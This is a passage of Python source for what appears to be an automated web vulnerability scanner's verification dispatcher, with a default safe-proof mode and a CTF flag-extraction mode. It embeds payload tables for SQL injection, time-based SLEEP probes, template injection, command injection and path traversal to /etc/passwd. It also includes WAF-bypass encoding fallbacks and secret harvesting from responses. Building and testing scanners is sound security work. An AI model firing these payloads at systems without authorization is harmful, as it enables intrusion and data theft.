#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""双档深层验证调度器：safe_proof（默认无害）与 ctf_extract（夺旗）。

约束：
1. resolve_verify_mode(profile) 仅在 'ctf' 时返回 'ctf_extract'，其余 fail-closed 为 'safe_proof'。
2. safe_proof 禁止状态变更写探针与批量业务数据拉取；请求统一经 runtime['request_fn'] 过 scope 与同源校验。
3. 尝试先暂存 pending_attempts，经 _finalize_finding_and_attempts 先构造校验 finding 再写 attempts。
4. 证据统一经 mvp/evidence_assert.assess_evidence 判定。
"""
from __future__ import annotations

import base64
import copy
import hashlib
import html
import json
import os
import re
import time
import urllib.parse

try:
    from . import auth, authz_queue, contracts, ctf_extract, l2_primitives, state
except ImportError:
    import auth
    import authz_queue
    import contracts
    import ctf_extract
    import l2_primitives
    import state

import evidence_assert  # noqa: E402
import rate_breaker as _rate_breaker  # noqa: E402

DEEP_VERIFY_MODES = ("safe_proof", "ctf_extract")
SUPPORTED_ATTACKS = frozenset({"sqli", "ssti", "lfi", "path_traversal", "ssrf", "cmdi", "xxe", "type_confusion"})


def nosql_verify_enabled() -> bool:
    """回滚开关：FX_NOSQL_VERIFY=0 时关闭 JSON/NoSQL 运算符三向+正交差分探测。"""
    return os.environ.get("FX_NOSQL_VERIFY", "1").strip() != "0"


def second_order_verify_enabled() -> bool:
    """回滚开关：FX_SECOND_ORDER_VERIFY=0 时关闭跨端点二阶存储型 SSTI/SQLi 回读验证。"""
    return os.environ.get("FX_SECOND_ORDER_VERIFY", "1").strip() != "0"


def _strict_readonly_active(rundir: str | None) -> bool:
    if not rundir:
        return False
    try:
        meta = state.read(rundir, "meta")
        if isinstance(meta, dict) and isinstance(meta.get("config"), dict):
            return meta["config"].get("strict_readonly") is True
    except Exception:                                             # noqa: BLE001
        pass
    return False


def _resolve_second_order_readback_urls(
    task: dict,
    endpoint: str,
    write_probe: dict | None,
    runtime: dict,
) -> list[str]:
    """解析同源二阶存储 GET 回读候选（最多 2 条；响应 Location/JSON 指针优先，其次任务显式或推断 readback URL）。"""
    if not second_order_verify_enabled() or not isinstance(task, dict):
        return []
    method = str(task.get("method") or "GET").strip().upper()
    if method not in ("POST", "PUT", "PATCH"):
        return []
    rundir = runtime.get("rundir") if isinstance(runtime, dict) else None
    if _strict_readonly_active(rundir):
        return []
    norm_origin = contracts.url_origin(endpoint)
    if not norm_origin:
        return []

    cands: list[str] = []
    if isinstance(write_probe, dict):
        wp_resp = write_probe.get("resp")
        wp_hdrs = dict(getattr(wp_resp, "headers", None) or {}) if wp_resp is not None else {}
        try:
            for u in l2_primitives.extract_response_readback_urls(
                endpoint,
                status=write_probe.get("status"),
                headers=wp_hdrs,
                body=str(write_probe.get("body") or ""),
            ):
                if isinstance(u, str) and u.strip():
                    cands.append(u.strip())
        except Exception:                                         # noqa: BLE001
            pass
    try:
        explicit_rb, _ = contracts.resolve_explicit_readback_urls(task, endpoint)
        for u in (explicit_rb or ()):
            if isinstance(u, str) and u.strip():
                cands.append(u.strip())
    except Exception:                                             # noqa: BLE001
        pass
    try:
        inferred = l2_primitives._infer_readback_url(task, endpoint)
        if isinstance(inferred, str) and inferred.strip():
            cands.append(inferred.strip())
    except Exception:                                             # noqa: BLE001
        pass

    out: list[str] = []
    seen: set[str] = set()
    for raw_u in cands:
        if not raw_u.startswith(("http://", "https://")):
            continue
        if contracts.url_origin(raw_u) != norm_origin:
            continue
        if raw_u not in seen:
            seen.add(raw_u)
            out.append(raw_u)
        if len(out) >= 2:
            break
    return out


def _send_readback_get(
    req_fn,
    audit_fn,
    rundir: str | None,
    task: dict,
    rb_url: str,
    *,
    source: str,
    phase: str,
    paired_write: dict | None = None,
) -> dict | None:
    try:
        resp = req_fn("GET", rb_url, timeout=8, allow_redirects=True)
    except Exception:                                             # noqa: BLE001
        return None
    if resp is None:
        return None
    status = getattr(resp, "status_code", None)
    body = getattr(resp, "text", None) or ""
    hdrs = l2_primitives._lower_headers(getattr(resp, "headers", None))
    ctype = hdrs.get("content-type", "")
    actor_id = getattr(resp, "identity_used", None) or "anonymous"
    ref, ln, lp = audit_fn(
        rundir,
        method="GET",
        url=rb_url,
        request_body="",
        status=status,
        body=body,
        identity=actor_id,
        source=source,
        extra={"phase": phase},
    )
    req_args = {"method": "GET", "url": rb_url}
    if isinstance(paired_write, dict):
        if isinstance(paired_write.get("req_args"), dict):
            pw_args = dict(paired_write["req_args"])
            req_args["paired_write"] = pw_args
            for _bk in ("data", "json", "body", "form"):
                if _bk in pw_args and pw_args[_bk] is not None:
                    req_args[_bk] = pw_args[_bk]
                    break
        if paired_write.get("value"):
            req_args["stored_payload"] = str(paired_write["value"])
    return {
        "resp": resp,
        "status": status,
        "body": body,
        "content_type": ctype,
        "url": rb_url,
        "method": "GET",
        "req_body": "",
        "req_args_json": json.dumps(req_args, ensure_ascii=False),
        "req_args": req_args,
        "actor_id": actor_id,
        "ref": ref or "",
        "line": ln,
        "log_path": lp or "",
    }

_SSTI_ARITH_PAIRS = (
    ("parallax (17*23)", "parallax {{17*23}}", "parallax {{19*29}}", "391", "551", "jinja_curly"),
    ("parallax (17*23)", "parallax ${17*23}", "parallax ${19*29}", "391", "551", "el_dollar"),
    ("parallax (17*23)", "parallax #{17*23}", "parallax #{19*29}", "391", "551", "ruby_hash"),
    ("parallax (17*23)", "parallax <%= 17*23 %>", "parallax <%= 19*29 %>", "391", "551", "erb_tag"),
)
_LFI_SAFE_PAYLOADS = (
    "../../../../etc/passwd",
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "..%252f..%252f..%252f..%252fetc%252fpasswd",
    "....//....//....//....//etc/passwd",
    "/etc/passwd",
)
_SQLI_DIFF_PAIRS = (
    ("' OR '1'='1", "' AND '1'='2"),
    ('" OR "1"="1', '" AND "1"="2'),
    ("' OR 1=1-- -", "' AND 1=2-- -"),
    ('" OR 1=1-- -', '" AND 1=2-- -'),
    ("' OR 1=1#", "' AND 1=2#"),
    ('" OR 1=1#', '" AND 1=2#'),
    ("admin' OR '1'='1'-- -", "admin' AND '1'='2'-- -"),
    ("1 OR 1=1", "1 AND 1=2"),
)
_SQLI_SECOND_ALGEBRAIC_PAIR = {
    "' OR '1'='1": ("' OR '2'='2", "' AND '2'='3"),
    '" OR "1"="1': ('" OR "2"="2', '" AND "2"="3'),
    "' OR 1=1-- -": ("' OR 2=2-- -", "' AND 2=3-- -"),
    '" OR 1=1-- -': ('" OR 2=2-- -', '" AND 2=3-- -'),
    "' OR 1=1#": ("' OR 2=2#", "' AND 2=3#"),
    '" OR 1=1#': ('" OR 2=2#', '" AND 2=3#'),
    ("admin' OR '1'='1'-- -"): ("admin' OR '2'='2'-- -", "admin' AND '2'='3'-- -"),
    "1 OR 1=1": ("1 OR 2=2", "1 AND 2=3"),
}
_SQLI_SAFE_META_PROBES = (
    ("' UNION SELECT ('parallax_sqli_' || (17*23))-- -", "parallax_sqli_391"),
    ("' UNION SELECT CONCAT('parallax_sqli_', 17*23)-- -", "parallax_sqli_391"),
    ("' UNION SELECT version()-- -", ""),
)
_SQLI_TIME_PROBES = (
    ("' OR SLEEP(2)-- -", "' OR SLEEP(0)-- -"),
    ("' || pg_sleep(2)-- -", "' || pg_sleep(0)-- -"),
)
_B64_CHUNK_RE = re.compile(r"\b[A-Za-z0-9+/]{16,4096}={0,2}\b")
_PARAM_HINT_RE = re.compile(r"(?:missing(?: required)?(?: query| body)? param(?:eter)?|parameter)\s*[:=]?\s*['\"]?([A-Za-z0-9_.-]{1,40})['\"]?", re.I)
_JSON_PARSE_ERR_RE = re.compile(
    r"(?:json(?:decode)?error|failed to decode json|json parse error|invalid json|"
    r"expecting value|unexpected token|malformed json|request body.*json)",
    re.I,
)
_SQLI_ERROR_RE = re.compile(
    r"(?:you have an error in your sql syntax|warning:\s*mysqli?_|unclosed quotation mark|"
    r"ora-\d{5}|sqlite_error|sqlite3?\.\w*error|postgresql.*error|pg_query|sqlstate\[|"
    r"same number of result columns|selects to the left and right|unknown column|"
    r"no such column|no such table|unterminated quoted string|syntax error near|near\s+[\"'])",
    re.I,
)
_CMDI_MARKER = "398752"
_CMDI_SAFE_TEMPLATES = (
    (";", "expr 17 \\* 23456"),
    ("|", "expr 17 \\* 23456"),
    ("\n", "expr 17 \\* 23456"),
    (";", "expr${IFS}17${IFS}\\*${IFS}23456"),
    ("|", "expr${IFS}17${IFS}\\*${IFS}23456"),
)
_CMDI_FILTER_HINT_RE = re.compile(
    r"(?:blocked|forbidden|filtered|waf|not allowed|command not allowed|illegal|"
    r"hack|attack|malicious|rejected|disallowed|denied)", re.I,
)
_XXE_INTERNAL_MARKER = "PARALLAXEINTERNAL77"

# 兼容单测引用的 CTF 解析别名（实现位于 ctf_extract）
_sql_metadata_candidates = ctf_extract.sql_metadata_candidates
_same_origin_l0_script_targets = ctf_extract.same_origin_l0_script_targets


def deep_verify_enabled() -> bool:
    """全局回滚开关：FX_DEEP_VERIFY=0 时零影响跳过深层验证。"""
    return os.environ.get("FX_DEEP_VERIFY", "1").strip() != "0"


def resolve_verify_mode(profile: str | None) -> str:
    """唯一分档函数：仅当 profile 规范化后为 'ctf' 时返回 'ctf_extract'；其余一律 fail-closed 返回 'safe_proof'。"""
    if isinstance(profile, str) and profile.strip().lower() == "ctf":
        return "ctf_extract"
    return "safe_proof"


def ctf_continue_on_safe_t3() -> bool:
    """ctf 档无旗 T3 继续提取开关：FX_CTF_CONTINUE_ON_SAFE_T3=0 时找到 T3 即停。"""
    return os.environ.get("FX_CTF_CONTINUE_ON_SAFE_T3", "1").strip() != "0"


def strict_contract_params_enabled() -> bool:
    """已知显式参数合同时抑制泛化默认参数盲猜开关：FX_DV_STRICT_CONTRACT_PARAMS=0 时无条件拼接 defaults。"""
    return os.environ.get("FX_DV_STRICT_CONTRACT_PARAMS", "1").strip() != "0"


def _is_goal_satisfied(finding, mode: str) -> bool:
    """当前档位的早停判定：safe_proof 有 finding 即满足；ctf_extract 仅命中旗标才满足。"""
    if not isinstance(finding, dict):
        return False
    if mode != "ctf_extract":
        return True
    if not ctf_continue_on_safe_t3():
        return True
    return finding.get("ctf_flag_matched") is True


def _sibling_default_value(field_name: str, form_defaults) -> str:
    """为写请求同表单兄弟字段生成无害基准值（合同默认值优先，其次按字段语义）。"""
    if isinstance(form_defaults, dict):
        val = form_defaults.get(field_name)
        if isinstance(val, str) and val.strip():
            return val.strip()[:64]
    low = str(field_name or "").strip().lower()
    if any(k in low for k in ("pass", "passwd", "pwd", "secret")):
        return "parallax_pass_123"
    if any(k in low for k in ("user", "login", "email", "account")):
        return "parallax_user"
    if any(k in low for k in ("submit", "button", "action", "go")):
        return "Submit"
    return "1"


def _write_probe_payload(task: dict, param: str, value: str) -> tuple[dict, list[str], dict]:
    """构造写请求载荷：目标参数用探测值，其余合同字段用固定无害类型化基准值补齐。"""
    rc = task.get("request_contract") if isinstance(task, dict) and isinstance(
        task.get("request_contract"), dict) else {}
    form_defaults = rc.get("form_defaults") if isinstance(rc.get("form_defaults"), dict) else {}
    param_types = rc.get("param_types") if isinstance(rc.get("param_types"), dict) else {}
    file_fields = set(contracts.sanitize_param_names(rc.get("file_fields") or ()))
    body_params = contracts.sanitize_param_names(rc.get("body_params") or ())
    if not body_params and form_defaults:
        body_params = contracts.sanitize_param_names(list(form_defaults.keys()))
    if contracts.structured_mutation_enabled():
        structured, _ptr = contracts.build_structured_write_payload(rc, param, value)
        if structured is not None:
            return structured, body_params, form_defaults
    use_json_types = bool(param_types and _write_encoding_first(task) == "json")
    payload = {}
    for other in body_params:
        if other == param or other in file_fields:
            continue
        if use_json_types and other in param_types:
            payload[other] = contracts.typed_default_value(
                other, param_types=param_types, form_defaults=form_defaults,
                as_json=True, fallback=_sibling_default_value(other, form_defaults),
            )
        else:
            payload[other] = _sibling_default_value(other, form_defaults)
    payload[param] = value
    return payload, body_params, form_defaults


def _write_encoding_first(task: dict) -> str:
    """按请求合同决定写探针首选编码：显式/暗示 JSON 且无表单语义才 JSON 先行。"""
    rc = task.get("request_contract") if isinstance(task, dict) and isinstance(
        task.get("request_contract"), dict) else {}
    ct = str(rc.get("content_type") or "").strip().lower()
    if "json" in ct:
        return "json"
    if ct and ("form" in ct or "multipart" in ct):
        return "form"
    form_page = rc.get("form_page") or task.get("form_page")
    if rc.get("json_like") is True and not form_page:
        return "json"
    return "form"


def _looks_like_json_parse_error(resp) -> bool:
    st = getattr(resp, "status_code", None)
    if st == 415:
        return True
    if st in (400, 422):
        return bool(_JSON_PARSE_ERR_RE.search(str(getattr(resp, "text", None) or "")))
    return False


def write_probe_allowed(task: dict | None, mode: str, *, allow_probe: bool | None = None) -> tuple[bool, str]:
    """状态变更写探针门禁：safe_proof 与未授权任务一律拒绝写探针，PUT/DELETE/PATCH 等高危写方法同样强受限。"""
    t = task if isinstance(task, dict) else {}
    atk = str(t.get("attack") or "").strip().lower()
    eff_allow = l2_primitives.resolve_state_probe_allowed(allow_probe)

    if atk == "state_change":
        err, _why = l2_primitives.state_change_write_gate_error(t, allow_probe=eff_allow)
        if err:
            return False, str(err)
        if mode != "ctf_extract" and not eff_allow:
            return False, "state_change_probe_disabled"
        return True, "ok"

    req_method = str(t.get("method") or "GET").strip().upper()
    if t.get("requires_state_mutation") is True or req_method in ("PUT", "DELETE", "PATCH"):
        if not eff_allow:
            return False, "state_change_probe_disabled"
        if t.get("allow_state_mutation") is not True:
            return False, "state_change_write_unauthorized"
    return True, "ok"


def _candidate_params(task: dict, attack: str, rundir: str | None) -> tuple[list[str], list[str]]:
    endpoint = str(task.get("endpoint") or "")
    rc = task.get("request_contract") if isinstance(task.get("request_contract"), dict) else {}
    q_names = []
    if endpoint:
        try:
            q_names = [k for k, _ in urllib.parse.parse_qsl(urllib.parse.urlsplit(endpoint).query, keep_blank_values=True)]
        except ValueError:
            q_names = []
    focus = contracts.sanitize_param_names(task.get("focus_params") or ())
    need = contracts.sanitize_param_names(task.get("need_params") or ())
    wm_params = []
    if rundir:
        try:
            wm = state.get_task_working_memory(rundir, state.root_task_id_of(task))
            if isinstance(wm, dict):
                wm_params = contracts.sanitize_param_names(wm.get("known_params") or ())
        except Exception:                                         # noqa: BLE001
            wm_params = []

    defaults = {
        "sqli": ["q", "id", "search", "query", "username"],
        "ssti": ["name", "tpl", "template", "text", "preview"],
        "lfi": ["file", "path", "name", "page", "template"],
        "path_traversal": ["file", "path", "name", "filename", "doc"],
        "ssrf": ["url", "target", "callback", "webhook", "uri"],
        "cmdi": ["cmd", "command", "host", "ip", "target"],
    }.get(attack, ["q", "id"])

    confirmed_p = contracts.sanitize_param_names(
        [task.get("_confirmed_param")] if isinstance(task.get("_confirmed_param"), str) and task.get("_confirmed_param") else ()
    )
    file_fields = set(contracts.sanitize_param_names(rc.get("file_fields") or ()))
    raw_rc_q = contracts.sanitize_param_names(rc.get("query_params") or ())
    raw_rc_b = contracts.sanitize_param_names(rc.get("body_params") or ())
    leaf_names = contracts.body_leaf_param_names(rc.get("body_leaf_pointers") or ())
    ordered_leaf = [p for p in leaf_names if p.lower() not in ("query", "variables")] + [
        p for p in leaf_names if p.lower() in ("query", "variables")
    ]
    path_names = [name for name, _idx in contracts.path_param_targets(endpoint, rc) if name]

    if strict_contract_params_enabled():
        scalar_focus = [p for p in focus if p not in file_fields]
        scalar_rc_b = [p for p in raw_rc_b if p not in file_fields]
        scalar_leaf = [p for p in ordered_leaf if p not in file_fields]
        explicit_q = list(dict.fromkeys(confirmed_p + focus + wm_params + need + q_names + raw_rc_q + path_names))
        explicit_b = list(dict.fromkeys(confirmed_p + scalar_focus + wm_params + need + scalar_leaf + scalar_rc_b))
        is_pure_file_upload = bool(
            (file_fields or rc.get("has_file_input") is True)
            and not explicit_b
        )
        q_cands = explicit_q if explicit_q else list(defaults)
        b_cands = explicit_b if explicit_b else ([] if is_pure_file_upload else list(defaults))
    else:
        q_cands = list(dict.fromkeys(confirmed_p + focus + wm_params + need + q_names + raw_rc_q + path_names + defaults))
        b_cands = list(dict.fromkeys(confirmed_p + focus + wm_params + need + ordered_leaf + raw_rc_b + defaults))
    return q_cands[:8], b_cands[:8]


def _decode_b64_printable_chunks(body_text: str, *, limit: int = 8) -> list[str]:
    if not isinstance(body_text, str) or len(body_text) < 16:
        return []
    decoded = []
    seen = set()
    for idx, m in enumerate(_B64_CHUNK_RE.finditer(body_text)):
        if idx >= limit:
            break
        tok = m.group(0)
        if tok in seen:
            continue
        seen.add(tok)
        pad = (-len(tok)) % 4
        if pad == 3:
            continue
        try:
            raw = base64.b64decode(tok + ("=" * pad), validate=False)
        except Exception:                                         # noqa: BLE001
            continue
        if not raw:
            continue
        txt = raw.decode("utf-8", "ignore").strip()
        if not txt:
            continue
        printable = sum(1 for ch in txt if ch.isprintable() or ch in "\r\n\t")
        if printable / max(1, len(txt)) >= 0.8:
            decoded.append(txt)
    return decoded


def _safe_update_wm(rundir: str | None, task: dict | None, patch: dict) -> None:
    if not rundir or not isinstance(task, dict):
        return
    rid = state.root_task_id_of(task)
    if not rid:
        return
    try:
        state.update_task_working_memory(rundir, rid, patch)
    except Exception:                                             # noqa: BLE001
        pass


def _update_wm_clues(rundir: str | None, task: dict, *, params=(), body_text: str = "", mode: str = "safe_proof") -> list[str]:
    if not rundir or not isinstance(task, dict) or not state.root_task_id_of(task):
        return []
    found_params = list(dict.fromkeys(
        str(p).strip() for p in (params or ()) if isinstance(p, str) and str(p).strip()
    ))
    found_paths: list[str] = []
    seen_paths = set()
    recorded_secrets = set()

    def _add_param(raw) -> None:
        p = str(raw or "").strip()
        if p and p not in found_params:
            found_params.append(p)

    def _add_path(raw) -> None:
        p = str(raw or "").strip().replace("\\", "/")
        if p and p not in seen_paths:
            seen_paths.add(p)
            found_paths.append(p)

    is_ctf = (mode == "ctf_extract")
    texts = []
    if isinstance(body_text, str) and body_text:
        texts.append(body_text)
        if is_ctf:
            texts.extend(_decode_b64_printable_chunks(body_text))
    origin = contracts.url_origin(str(task.get("endpoint") or ""))
    if isinstance(body_text, str) and body_text and origin:
        try:
            import artifact_ingest as _aing
            if _aing.artifact_ingest_enabled():
                ing_res = _aing.ingest_leaked_artifact(
                    body_text,
                    source_url=str(task.get("endpoint") or ""),
                    target_origin=origin,
                    rundir=rundir,
                    source_task_id=str(task.get("task_id") or ""),
                    decode_base64=is_ctf,
                )
                if is_ctf:
                    for p in (ing_res.get("observed_params") or ()):
                        _add_param(p)
                for drec in (ing_res.get("derived_records") or ()):
                    _safe_update_wm(rundir, task, {"derived_artifacts": [drec]})
        except Exception:                                         # noqa: BLE001
            pass
    for txt in texts:
        for m in _PARAM_HINT_RE.finditer(txt):
            _add_param(m.group(1))
        if not is_ctf:
            continue
        ctf_params, ctf_files, ctf_secrets = ctf_extract.extract_ctf_text_clues(txt)
        for cp in ctf_params:
            _add_param(cp)
        for p in ctf_files:
            _add_path(p)
            if len(found_paths) >= 12:
                break
        for name, val in ctf_secrets:
            if (name, val) in recorded_secrets:
                continue
            recorded_secrets.add((name, val))
            try:
                kind = state.classify_derived_artifact_kind(name, val) or "secret"
                rec = state.record_derived_artifact(
                    rundir,
                    {
                        "kind": kind,
                        "name": name[:80],
                        "value": val,
                        "origin": origin,
                        "source_task_id": str(task.get("task_id") or ""),
                    },
                    target_origin=origin,
                )
                _safe_update_wm(rundir, task, {"derived_artifacts": [rec]})
            except Exception:                                     # noqa: BLE001
                pass
    patch = {"profile": "ctf" if is_ctf else "blackbox"}
    if found_params:
        patch["known_params"] = found_params
    if found_paths:
        patch["known_paths"] = found_paths[:12]
    _safe_update_wm(rundir, task, patch)
    return found_paths


def _wm_clues_signature(rundir: str | None, task: dict | None) -> str:
    if not rundir or not isinstance(task, dict):
        return ""
    rid = state.root_task_id_of(task)
    if not rid:
        return ""
    try:
        wm = state.get_task_working_memory(rundir, rid)
    except Exception:                                             # noqa: BLE001
        return ""
    if not isinstance(wm, dict):
        return ""
    kp = sorted(str(x) for x in (wm.get("known_params") or ()) if isinstance(x, str) and x)
    kpath = sorted(str(x) for x in (wm.get("known_paths") or ()) if isinstance(x, str) and x)
    if not kp and not kpath:
        return ""
    raw = "|".join(kp) + "::" + "|".join(kpath)
    return hashlib.sha1(raw.encode("utf-8", "replace")).hexdigest()[:16]


def _record_dv_history(
    rundir: str | None,
    task: dict,
    *,
    kind: str,
    mode: str,
    outcome: str,
    reason: str,
    evidence_refs: list[str] | None = None,
) -> None:
    clues_sig = _wm_clues_signature(rundir, task)
    _safe_update_wm(
        rundir,
        task,
        {
            "endpoint": str((task or {}).get("endpoint") or ""),
            "method": str((task or {}).get("method") or "GET").upper(),
            "attack": str((task or {}).get("attack") or "").lower(),
            "profile": "ctf" if mode == "ctf_extract" else "blackbox",
            "deep_verify_history": [
                {
                    "kind": str(kind or ""),
                    "mode": str(mode or "safe_proof"),
                    "outcome": str(outcome or ""),
                    "reason": str(reason or "unknown"),
                    "clues_sig": clues_sig,
                    "evidence_refs": list(evidence_refs or ()),
                }
            ],
        },
    )


def _send_probe(req_fn, audit_fn, rundir, task, *, method: str, endpoint: str, param: str, value: str, source: str, phase: str):
    parts = urllib.parse.urlsplit(endpoint)
    req_method = str(method or "GET").upper()
    req_body = None
    req_args = {"method": req_method, "url": endpoint}
    t0 = time.monotonic()
    rc_task = task.get("request_contract") if isinstance(task, dict) and isinstance(
        task.get("request_contract"), dict) else {}
    if req_method in ("GET", "HEAD", "OPTIONS"):
        path_url = None
        if l2_primitives._param_is_path_target(endpoint, rc_task, param, req_method):
            path_url = contracts.mutate_url_path_param(endpoint, rc_task, param, value)
        if path_url:
            url = path_url
        else:
            q = dict(urllib.parse.parse_qsl(parts.query, keep_blank_values=True))
            q[param] = value
            url = urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path, urllib.parse.urlencode(q, doseq=True), ""))
        req_args = {"method": req_method, "url": url, "data": {param: value}}
        try:
            resp = req_fn(req_method, url, timeout=10, allow_redirects=False)
        except Exception:                                         # noqa: BLE001
            return None
    else:
        url = endpoint
        payload, _body_params, _form_defaults = _write_probe_payload(task, param, value)
        structured_payload = False
        if contracts.structured_mutation_enabled():
            st_check, _st_ptr = contracts.build_structured_write_payload(rc_task, param, value)
            structured_payload = st_check is not None
        is_list_payload = isinstance(payload, list)
        ct_task = str(rc_task.get("content_type") or "").lower()
        is_multipart = bool(
            not is_list_payload
            and (
                "multipart/form-data" in ct_task
                or (not ct_task and (rc_task.get("has_file_input") is True or rc_task.get("file_fields")))
            )
        )
        mp_files = l2_primitives._multipart_files_for_contract(rc_task) if is_multipart else {}
        first_enc = (
            "multipart" if is_multipart
            else ("json" if (structured_payload or is_list_payload) else _write_encoding_first(task))
        )

        def _send_write(enc: str):
            nonlocal req_body, req_args
            if enc == "form" and isinstance(payload, dict):
                flat_form = {
                    k: (
                        json.dumps(v, ensure_ascii=False)
                        if isinstance(v, (dict, list))
                        else ("true" if v is True else ("false" if v is False else v))
                    )
                    for k, v in payload.items()
                }
                req_body = urllib.parse.urlencode(flat_form, doseq=True)
                req_args = {"method": req_method, "url": url, "data": dict(flat_form)}
                return req_fn(req_method, url, data=dict(flat_form), timeout=10, allow_redirects=False)
            if enc == "multipart" and isinstance(payload, dict):
                flat_form = {
                    str(k): (
                        json.dumps(v, ensure_ascii=False)
                        if isinstance(v, (dict, list))
                        else ("true" if v is True else ("false" if v is False else str(v)))
                    )
                    for k, v in payload.items()
                    if str(k) not in set(mp_files.keys())
                }
                req_body = json.dumps({"fields": flat_form, "files": sorted(mp_files.keys())}, ensure_ascii=False)
                req_args = {"method": req_method, "url": url, "data": dict(flat_form)}
                kw_mp = {"data": flat_form or None}
                if mp_files:
                    kw_mp["files"] = mp_files
                return req_fn(req_method, url, timeout=10, allow_redirects=False, **kw_mp)
            if enc == "json_unicode":
                req_body = l2_primitives.encode_json_unicode_values(payload)
                req_args = {
                    "method": req_method,
                    "url": url,
                    "data": req_body,
                    "headers": {"Content-Type": "application/json"},
                }
                return req_fn(
                    req_method,
                    url,
                    data=req_body.encode("utf-8"),
                    headers={"Content-Type": "application/json"},
                    timeout=10,
                    allow_redirects=False,
                )
            json_body = copy.deepcopy(payload) if isinstance(payload, (dict, list)) else {}
            req_body = json.dumps(json_body, ensure_ascii=False)
            req_args = {"method": req_method, "url": url, "json": json_body}
            return req_fn(req_method, url, json=json_body, timeout=10, allow_redirects=False)

        try:
            resp = _send_write(first_enc)
            if resp is None:
                return None
            st = getattr(resp, "status_code", None)
            waf_sig = (
                _rate_breaker.classify_defense_signal(
                    st,
                    headers=getattr(resp, "headers", None),
                    body=(getattr(resp, "text", None) or "")[:8192],
                )
                if (st in (403, 406) and l2_primitives.feedback_bypass_enabled())
                else {"blocked": False}
            )
            if first_enc == "json":
                if (
                    st == 403
                    and waf_sig.get("blocked")
                    and waf_sig.get("kind") == "waf_block"
                    and l2_primitives.feedback_bypass_enabled()
                    and _rate_breaker.unified_rate_guard_enabled()
                ):
                    surv_guard = _rate_breaker.current_run_guard()
                    if surv_guard is not None and not surv_guard.waf_observed(url):
                        surv_guard.record_response(
                            url, 403, getattr(resp, "headers", None),
                            (getattr(resp, "text", None) or "")[:8192],
                        )
                    if surv_guard is None or surv_guard.waf_observed(url):
                        t0 = time.monotonic()
                        u_resp = _send_write("json_unicode")
                        if u_resp is not None:
                            resp = u_resp
                            st = getattr(u_resp, "status_code", 500)
                            if st < 400:
                                _safe_update_wm(rundir, task, {"filtered_chars": ["carrier_fallback:json_unicode"]})
                allow_form_fallback = (
                    not is_list_payload
                    and isinstance(payload, dict)
                    and not (
                        structured_payload
                        and ("json" in ct_task or isinstance(rc_task.get("graphql_op"), dict))
                    )
                )
                if allow_form_fallback and st >= 400 and (
                    (st == 415 if structured_payload else st in (400, 415, 422))
                    or (l2_primitives.feedback_bypass_enabled() and st == 406)
                ):
                    t0 = time.monotonic()
                    alt_resp = _send_write("form")
                    if alt_resp is not None:
                        resp = alt_resp
                        if getattr(alt_resp, "status_code", 500) < 400:
                            _safe_update_wm(rundir, task, {"filtered_chars": ["carrier_fallback:form"]})
            elif _looks_like_json_parse_error(resp) or (l2_primitives.feedback_bypass_enabled() and (st == 406 or waf_sig.get("blocked"))):
                t0 = time.monotonic()
                alt_resp = _send_write("json")
                if alt_resp is not None:
                    resp = alt_resp
                    alt_st = getattr(alt_resp, "status_code", 500)
                    if alt_st < 400:
                        _safe_update_wm(rundir, task, {"filtered_chars": ["carrier_fallback:json"]})
                    elif (
                        alt_st == 403
                        and l2_primitives.feedback_bypass_enabled()
                        and _rate_breaker.unified_rate_guard_enabled()
                        and l2_primitives._is_waf_block_403(alt_resp)
                    ):
                        surv_guard = _rate_breaker.current_run_guard()
                        if surv_guard is not None and not surv_guard.waf_observed(url):
                            surv_guard.record_response(
                                url, 403, getattr(alt_resp, "headers", None),
                                (getattr(alt_resp, "text", None) or "")[:8192],
                            )
                        if surv_guard is None or surv_guard.waf_observed(url):
                            t0 = time.monotonic()
                            u_resp = _send_write("json_unicode")
                            if u_resp is not None:
                                resp = u_resp
                                if getattr(u_resp, "status_code", 500) < 400:
                                    _safe_update_wm(rundir, task, {"filtered_chars": ["carrier_fallback:json_unicode"]})
            if waf_sig.get("blocked"):
                _safe_update_wm(rundir, task, {"filtered_chars": [f"defense:{waf_sig.get('rule') or 'waf_block'}"]})
            if resp is None:
                return None
        except Exception:                                         # noqa: BLE001
            return None
    elapsed_ms = round(max(0.0, (time.monotonic() - t0) * 1000.0), 2)

    body = getattr(resp, "text", None) or ""
    status = getattr(resp, "status_code", None)
    actor_id = getattr(resp, "identity_used", None) or "anonymous"
    hdrs = l2_primitives._lower_headers(getattr(resp, "headers", None))
    ctype = hdrs.get("content-type", "")
    ref, ln, lp = audit_fn(
        rundir,
        method=req_method,
        url=url,
        request_body=req_body,
        status=status,
        body=body,
        identity=actor_id,
        source=source,
        extra={"phase": phase, "param": param},
    )
    return {
        "resp": resp,
        "status": status,
        "body": body,
        "content_type": ctype,
        "url": url,
        "method": req_method,
        "param": param,
        "value": value,
        "req_body": req_body,
        "req_args_json": json.dumps(req_args, ensure_ascii=False),
        "req_args": req_args,
        "actor_id": actor_id,
        "elapsed_ms": elapsed_ms,
        "ref": ref or "",
        "line": ln,
        "log_path": lp or "",
    }


def _commit_t3_finding(
    task: dict,
    *,
    attack: str,
    mode: str,
    endpoint: str,
    method: str,
    verdict: dict,
    title: str,
    probe: dict,
    ev_refs: list[str],
    pending_attempts: list[dict],
    attempts_out: list[dict] | None,
    rundir: str | None,
    source_tag: str,
) -> dict | None:
    verdict = l2_primitives._pin_task_resource(verdict, endpoint)
    reason = str(verdict.get("reason") or "")
    body = str(probe.get("body") or "")
    if pending_attempts:
        v_fields = l2_primitives._verdict_attempt_fields(verdict)
        matched_atts = [a for a in pending_attempts if isinstance(a, dict) and a.get("matched")]
        for att in (matched_atts or [pending_attempts[-1]]):
            if isinstance(att, dict):
                att.update(v_fields)
    finding = l2_primitives._commit_confirmed_finding(
        task, pending_attempts, attempts_out,
        attack=attack, endpoint=endpoint, method=method, title=title,
        model_evidence=body[:600],
        request=dict(probe.get("req_args") or {"method": method, "url": endpoint}),
        response_short=body[:200],
        evidence_ref=ev_refs[0] if ev_refs else (probe.get("ref") or ""),
        evidence_refs=list(dict.fromkeys([r for r in ev_refs if r])),
        source=f"harness:deep_verify:{source_tag}",
        reason=reason, verdict=verdict,
        extra_fields={"deep_verify_mode": mode, "missing": []},
    )
    if finding is not None:
        _record_dv_history(
            rundir, task, kind=attack, mode=mode, outcome="confirmed",
            reason=reason, evidence_refs=finding.get("evidence_refs") or [],
        )
    return finding


def _assess_and_commit(
    task: dict,
    runtime: dict,
    *,
    attack: str,
    assert_kind: str | None = None,
    mode: str,
    endpoint: str,
    method: str,
